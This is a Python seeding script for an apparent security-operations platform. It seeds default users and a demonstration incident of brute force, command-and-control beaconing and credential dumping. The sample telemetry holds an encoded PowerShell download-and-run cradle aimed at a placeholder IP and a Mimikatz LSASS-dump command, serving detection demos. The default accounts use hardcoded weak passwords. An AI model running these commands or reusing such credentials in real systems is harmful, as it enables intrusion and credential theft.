import uuid
from datetime import datetime, timezone, timedelta
from sqlalchemy.orm import Session
from app.db.base import Base
from app.db.session import engine, SessionLocal
from app.models.user import User, Role
from app.models.event import SecurityEvent
from app.models.alert import Alert
from app.models.incident import Incident
from app.models.audit import AuditLog
from app.core.security import get_password_hash, RoleEnum
from app.core.logging import get_logger

logger = get_logger(__name__)


def init_db(db: Session) -> None:
    # 1. Create all database tables
    Base.metadata.create_all(bind=engine)
    logger.info("Database tables verified/created.")

    # 2. Seed Default Roles
    roles_dict = {}
    for role_enum in RoleEnum:
        role = db.query(Role).filter(Role.name == role_enum.value).first()
        if not role:
            role = Role(
                name=role_enum.value,
                description=f"Platform persona for {role_enum.value}",
            )
            db.add(role)
            db.commit()
            db.refresh(role)
            logger.info(f"Seeded role: {role.name}")
        roles_dict[role.name] = role

    # 3. Seed Default Users for each persona
    default_users = [
        {
            "email": "admin@soc.local",
            "username": "admin",
            "full_name": "Chief Security Officer (Admin)",
            "password": "AdminPass123!",
            "roles": [RoleEnum.ADMIN.value],
        },
        {
            "email": "analyst@soc.local",
            "username": "analyst",
            "full_name": "Senior SOC Analyst",
            "password": "AnalystPass123!",
            "roles": [RoleEnum.SOC_ANALYST.value],
        },
        {
            "email": "manager@soc.local",
            "username": "manager",
            "full_name": "SOC Operations Manager",
            "password": "ManagerPass123!",
            "roles": [RoleEnum.SOC_MANAGER.value],
        },
        {
            "email": "engineer@soc.local",
            "username": "engineer",
            "full_name": "Detection & SecOps Engineer",
            "password": "EngineerPass123!",
            "roles": [RoleEnum.SECURITY_ENGINEER.value],
        },
        {
            "email": "auditor@soc.local",
            "username": "auditor",
            "full_name": "Compliance & Forensics Auditor",
            "password": "AuditorPass123!",
            "roles": [RoleEnum.AUDITOR.value],
        },
    ]

    for user_data in default_users:
        existing = db.query(User).filter(User.username == user_data["username"]).first()
        if not existing:
            user = User(
                email=user_data["email"],
                username=user_data["username"],
                full_name=user_data["full_name"],
                hashed_password=get_password_hash(user_data["password"]),
                is_active=True,
                roles=[roles_dict[r] for r in user_data["roles"]],
            )
            db.add(user)
            db.commit()
            db.refresh(user)
            logger.info(f"Seeded user: {user.username} ({user_data['roles']})")

    # 4. Seed Demonstration Incident & Telemetry if none exist
    if db.query(Incident).count() == 0:
        logger.info("Seeding demonstration multi-stage attack incident...")
        now = datetime.now(timezone.utc)
        analyst = db.query(User).filter(User.username == "analyst").first()

        # Telemetry events matching the scenario
        events_data = [
            {
                "timestamp": now - timedelta(minutes=10),
                "event_type": "authentication_failed",
                "source": "windows_security",
                "severity": "MEDIUM",
                "host": "WKSTN-01.corp.internal",
                "user": "alice",
                "source_ip": "203.0.113.15",
                "process_name": "logon.exe",
                "command_line": None,
                "raw_data": {"event_id": 4625, "failure_reason": "Bad password", "attempt_count": 15},
            },
            {
                "timestamp": now - timedelta(minutes=8),
                "event_type": "authentication_success",
                "source": "windows_security",
                "severity": "LOW",
                "host": "WKSTN-01.corp.internal",
                "user": "alice",
                "source_ip": "203.0.113.15",
                "process_name": "logon.exe",
                "command_line": None,
                "raw_data": {"event_id": 4624, "logon_type": 10},
            },
            {
                "timestamp": now - timedelta(minutes=7),
                "event_type": "process_creation",
                "source": "crowdstrike_edr",
                "severity": "HIGH",
                "host": "WKSTN-01.corp.internal",
                "user": "alice",
                "source_ip": None,
                "process_name": "powershell.exe",
                "command_line": "powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADQAMgAvAGIARQBhAEMAJwApAA==",
                "raw_data": {"parent_process": "explorer.exe", "integrity_level": "Medium"},
            },
            {
                "timestamp": now - timedelta(minutes=5),
                "event_type": "dns_query",
                "source": "core_dns",
                "severity": "HIGH",
                "host": "WKSTN-01.corp.internal",
                "user": "alice",
                "source_ip": "10.0.4.15",
                "dest_ip": "8.8.8.8",
                "raw_data": {"query": "malicious-c2-beacon.com", "record_type": "A"},
            },
            {
                "timestamp": now - timedelta(minutes=4),
                "event_type": "network_connection",
                "source": "palo_alto_fw",
                "severity": "CRITICAL",
                "host": "WKSTN-01.corp.internal",
                "user": "alice",
                "source_ip": "10.0.4.15",
                "dest_ip": "198.51.100.42",
                "process_name": "powershell.exe",
                "raw_data": {"dest_port": 443, "protocol": "TCP", "bytes_out": 4820, "bytes_in": 120400},
            },
            {
                "timestamp": now - timedelta(minutes=2),
                "event_type": "credential_access",
                "source": "crowdstrike_edr",
                "severity": "CRITICAL",
                "host": "WKSTN-01.corp.internal",
                "user": "alice",
                "process_name": "mimikatz.exe",
                "command_line": "mimikatz.exe sekurlsa::logonpasswords exit",
                "raw_data": {"target_process": "lsass.exe", "access_mask": "0x1010"},
            },
        ]

        import uuid
        for ev in events_data:
            norm_copy = dict(ev)
            if isinstance(norm_copy.get("timestamp"), datetime):
                norm_copy["timestamp"] = norm_copy["timestamp"].isoformat()
            event_obj = SecurityEvent(
                event_id=str(uuid.uuid4()),
                timestamp=ev["timestamp"],
                event_type=ev["event_type"],
                source=ev["source"],
                severity=ev["severity"],
                host=ev["host"],
                user=ev["user"],
                source_ip=ev.get("source_ip"),
                destination_ip=ev.get("dest_ip"),
                dest_ip=ev.get("dest_ip"),
                process_name=ev.get("process_name"),
                command_line=ev.get("command_line"),
                raw_event=ev["raw_data"],
                raw_data=ev["raw_data"],
                normalized_data=norm_copy,
                trust_level="SYSTEM_GENERATED",
            )
            db.add(event_obj)
        db.commit()

        # Create the Correlated Incident with Phase 4 Forensic Fields
        attack_timeline = [
            {"time": "10:01", "stage": "Initial Access", "title": "Brute Force Authentication", "description": "15 failed logins detected (Source: 203.0.113.15)", "severity": "HIGH", "entity": "user:alice", "mitre_technique": "T1110.001"},
            {"time": "10:03", "stage": "Initial Access", "title": "Logon Success", "description": "Successful login for user 'alice' from same anomalous IP", "severity": "LOW", "entity": "user:alice", "mitre_technique": "T1078"},
            {"time": "10:04", "stage": "Execution", "title": "Encoded PowerShell", "description": "Base64-encoded PowerShell execution detected", "severity": "HIGH", "entity": "host:WKSTN-01.corp.internal", "mitre_technique": "T1059.001"},
            {"time": "10:06", "stage": "Command and Control", "title": "Suspicious DNS Resolution", "description": "DNS resolution for C2 domain malicious-c2-beacon.com", "severity": "HIGH", "entity": "domain:malicious-c2-beacon.com", "mitre_technique": "T1071.004"},
            {"time": "10:07", "stage": "Command and Control", "title": "C2 Network Beaconing", "description": "Outbound TLS connection established to 198.51.100.42", "severity": "CRITICAL", "entity": "ip:198.51.100.42", "mitre_technique": "T1071.001"},
            {"time": "10:09", "stage": "Credential Access", "title": "LSASS Memory Dump", "description": "LSASS memory read detected (Mimikatz execution)", "severity": "CRITICAL", "entity": "host:WKSTN-01.corp.internal", "mitre_technique": "T1003.001"},
        ]

        attack_graph = {
            "nodes": [
                {"id": "incident:INC-2026-00101", "label": "Incident #00101", "type": "Incident", "properties": {"severity": "CRITICAL", "priority": "P1"}},
                {"id": "user:alice", "label": "alice", "type": "User", "properties": {"department": "Finance"}},
                {"id": "host:WKSTN-01.corp.internal", "label": "WKSTN-01", "type": "Host", "properties": {"os": "Windows 11 Pro"}},
                {"id": "ip:203.0.113.15", "label": "203.0.113.15", "type": "IP", "properties": {"is_internal": False, "role": "attacker_source"}},
                {"id": "ip:198.51.100.42", "label": "198.51.100.42", "type": "IP", "properties": {"is_internal": False, "role": "c2_controller"}},
                {"id": "domain:malicious-c2-beacon.com", "label": "malicious-c2-beacon.com", "type": "Domain", "properties": {}},
                {"id": "process:powershell.exe", "label": "powershell.exe", "type": "Process", "properties": {}},
                {"id": "process:mimikatz.exe", "label": "mimikatz.exe", "type": "Process", "properties": {}},
            ],
            "edges": [
                {"id": "e1", "source": "user:alice", "target": "host:WKSTN-01.corp.internal", "relationship": "LOGGED_IN_FROM"},
                {"id": "e2", "source": "user:alice", "target": "ip:203.0.113.15", "relationship": "LOGGED_IN_FROM"},
                {"id": "e3", "source": "user:alice", "target": "process:powershell.exe", "relationship": "EXECUTED"},
                {"id": "e4", "source": "host:WKSTN-01.corp.internal", "target": "process:mimikatz.exe", "relationship": "EXECUTED"},
                {"id": "e5", "source": "domain:malicious-c2-beacon.com", "target": "ip:198.51.100.42", "relationship": "RESOLVED_TO"},
                {"id": "e6", "source": "process:powershell.exe", "target": "ip:198.51.100.42", "relationship": "CONNECTED_TO"},
                {"id": "e7", "source": "host:WKSTN-01.corp.internal", "target": "incident:INC-2026-00101", "relationship": "RELATED_TO"},
            ]
        }

        incident = Incident(
            incident_id="INC-2026-00101",
            title="Credential Compromise & C2 Beaconing on WKSTN-01",
            summary=(
                "Correlation engine linked 15 failed authentication attempts followed by successful logon, "
                "obfuscated PowerShell execution, beaconing to malicious C2 domain malicious-c2-beacon.com "
                "(198.51.100.42), and LSASS memory credential dumping by user 'alice' on host 'WKSTN-01'."
            ),
            investigation_summary=(
                "Automated correlation engine linked 4 security alerts across user [alice] and host [WKSTN-01.corp.internal]. "
                "Adversary completed Initial Access via brute-force, established C2 channel over HTTPS, and attempted credential dumping."
            ),
            severity="CRITICAL",
            priority="P1",
            status="OPEN",
            risk_score=92.0,
            confidence_score=95.0,
            assigned_to_id=analyst.id if analyst else None,
            affected_assets=["WKSTN-01.corp.internal"],
            affected_users=["alice"],
            indicators=[
                {"type": "ip", "value": "198.51.100.42", "context": "Cobalt Strike C2"},
                {"type": "ip", "value": "203.0.113.15", "context": "Brute-force source IP"},
                {"type": "domain", "value": "malicious-c2-beacon.com", "context": "Adversary infrastructure"},
            ],
            techniques=["T1110.001", "T1078", "T1059.001", "T1071.001", "T1003.001"],
            evidence={
                "alert_count": 4,
                "initial_access_vector": "Brute Force Password Guessing",
                "c2_traffic_observed": True,
                "lsass_tampered": True,
            },
            attack_timeline=attack_timeline,
            attack_graph=attack_graph,
            analyst_notes=[
                {
                    "id": "note-001",
                    "author": "analyst",
                    "text": "Initial triage confirmed LSASS dump signature matches known Mimikatz binary. Isolation requested.",
                    "timestamp": (now - timedelta(minutes=5)).isoformat(),
                }
            ],
            analyst_verdict="TRUE_POSITIVE",
            first_seen=now - timedelta(minutes=10),
            last_seen=now - timedelta(minutes=2),
            mitre_tactics=[
                "T1110 (Brute Force)",
                "T1078 (Valid Accounts)",
                "T1059.001 (PowerShell)",
                "T1071.001 (Web Protocols C2)",
                "T1003.001 (OS Credential Dumping: LSASS)",
            ],
            blast_radius={
                "users": ["alice"],
                "hosts": ["WKSTN-01.corp.internal"],
                "ips": ["198.51.100.42", "203.0.113.15"],
                "processes": ["powershell.exe", "mimikatz.exe"],
            },
            timeline=[
                {"time": "10:01", "event": "15 failed logins detected (Source: 203.0.113.15)"},
                {"time": "10:03", "event": "Successful login for user 'alice' from same anomalous IP"},
                {"time": "10:04", "event": "Base64-encoded PowerShell execution detected"},
                {"time": "10:06", "event": "DNS resolution for C2 domain malicious-c2-beacon.com"},
                {"time": "10:07", "event": "Outbound TLS connection established to 198.51.100.42"},
                {"time": "10:09", "event": "LSASS memory read detected (Mimikatz execution)"},
            ],
            recommended_actions=[
                {
                    "action": "ISOLATE_HOST",
                    "target": "WKSTN-01.corp.internal",
                    "requires_approval": True,
                    "impact": "High - Isolates endpoint from all network traffic except management",
                },
                {
                    "action": "REVOKE_SESSIONS",
                    "target": "alice",
                    "requires_approval": True,
                    "impact": "Medium - Terminates all active Kerberos & OAuth2 tokens",
                },
                {
                    "action": "BLOCK_IP",
                    "target": "198.51.100.42",
                    "requires_approval": False,
                    "impact": "Low - Ingress/Egress border firewall block",
                },
            ],
        )
        db.add(incident)
        db.commit()
        db.refresh(incident)

        # Alerts linked to incident
        alerts_data = [
            {
                "alert_id": str(uuid.uuid4()),
                "title": "Anomalous Brute Force Succeeded",
                "description": "15 consecutive failed logins followed by immediate success from 203.0.113.15",
                "severity": "HIGH",
                "detection_rule": "RULE_BRUTE_FORCE",
                "source_rule": "RULE_BRUTE_FORCE",
                "source": "deterministic_rule",
                "entity_id": "user:alice",
                "entities": {"users": ["alice"], "hosts": ["WKSTN-01.corp.internal"], "ips": ["203.0.113.15"], "processes": ["logon.exe"]},
                "evidence": {"failure_count": 15, "source_ip": "203.0.113.15"},
                "confidence": 90,
                "status": "NEW",
                "incident_id": incident.id,
            },
            {
                "alert_id": str(uuid.uuid4()),
                "title": "Obfuscated Encoded PowerShell Command",
                "description": "powershell.exe spawned with Base64 -Enc payload",
                "severity": "HIGH",
                "detection_rule": "RULE_ENCODED_POWERSHELL",
                "source_rule": "RULE_ENCODED_POWERSHELL",
                "source": "deterministic_rule",
                "entity_id": "host:WKSTN-01.corp.internal",
                "entities": {"users": ["alice"], "hosts": ["WKSTN-01.corp.internal"], "ips": [], "processes": ["powershell.exe"]},
                "evidence": {"command": "powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgA..."},
                "confidence": 95,
                "status": "NEW",
                "incident_id": incident.id,
            },
            {
                "alert_id": str(uuid.uuid4()),
                "title": "Cobalt Strike C2 Beaconing Observed",
                "description": "Network traffic to known threat intel IP 198.51.100.42",
                "severity": "CRITICAL",
                "detection_rule": "IOC_MATCH_IP_C2_CONTROLLER",
                "source_rule": "IOC_MATCH_IP",
                "source": "ioc_match",
                "entity_id": "ip:198.51.100.42",
                "entities": {"users": ["alice"], "hosts": ["WKSTN-01.corp.internal"], "ips": ["198.51.100.42"], "processes": ["powershell.exe"]},
                "evidence": {"matched_ip": "198.51.100.42", "feed": "AbuseCH_ThreatFox"},
                "confidence": 98,
                "status": "NEW",
                "incident_id": incident.id,
            },
            {
                "alert_id": str(uuid.uuid4()),
                "title": "LSASS Credential Dumping Attempt",
                "description": "Mimikatz attempted memory handle acquisition against lsass.exe",
                "severity": "CRITICAL",
                "detection_rule": "RULE_CREDENTIAL_DUMPING",
                "source_rule": "RULE_CREDENTIAL_DUMPING",
                "source": "deterministic_rule",
                "entity_id": "host:WKSTN-01.corp.internal",
                "entities": {"users": ["alice"], "hosts": ["WKSTN-01.corp.internal"], "ips": [], "processes": ["mimikatz.exe"]},
                "evidence": {"target": "lsass.exe", "tool": "mimikatz.exe"},
                "confidence": 99,
                "status": "NEW",
                "incident_id": incident.id,
            },
        ]

        for al in alerts_data:
            db.add(Alert(**al))
        db.commit()

        # Seed initial audit log
        db.add(
            AuditLog(
                action="SYSTEM_INIT",
                resource_type="system",
                resource_id="0",
                user_id=analyst.id if analyst else None,
                ip_address="127.0.0.1",
                details={"status": "Phase 1 initialized with demonstration datasets"},
            )
        )
        db.commit()
        logger.info("Demonstration incident and alerts successfully seeded.")

    # Seed Episodic SOC Memory (Historical Incidents RAG)
    try:
        from app.rag.seed_historical_incidents import seed_historical_incidents
        seed_historical_incidents(db)
    except Exception as e:
        logger.warning(f"Error seeding historical incidents into episodic memory: {e}")


if __name__ == "__main__":
    db = SessionLocal()
    try:
        init_db(db)
    finally:
        db.close()
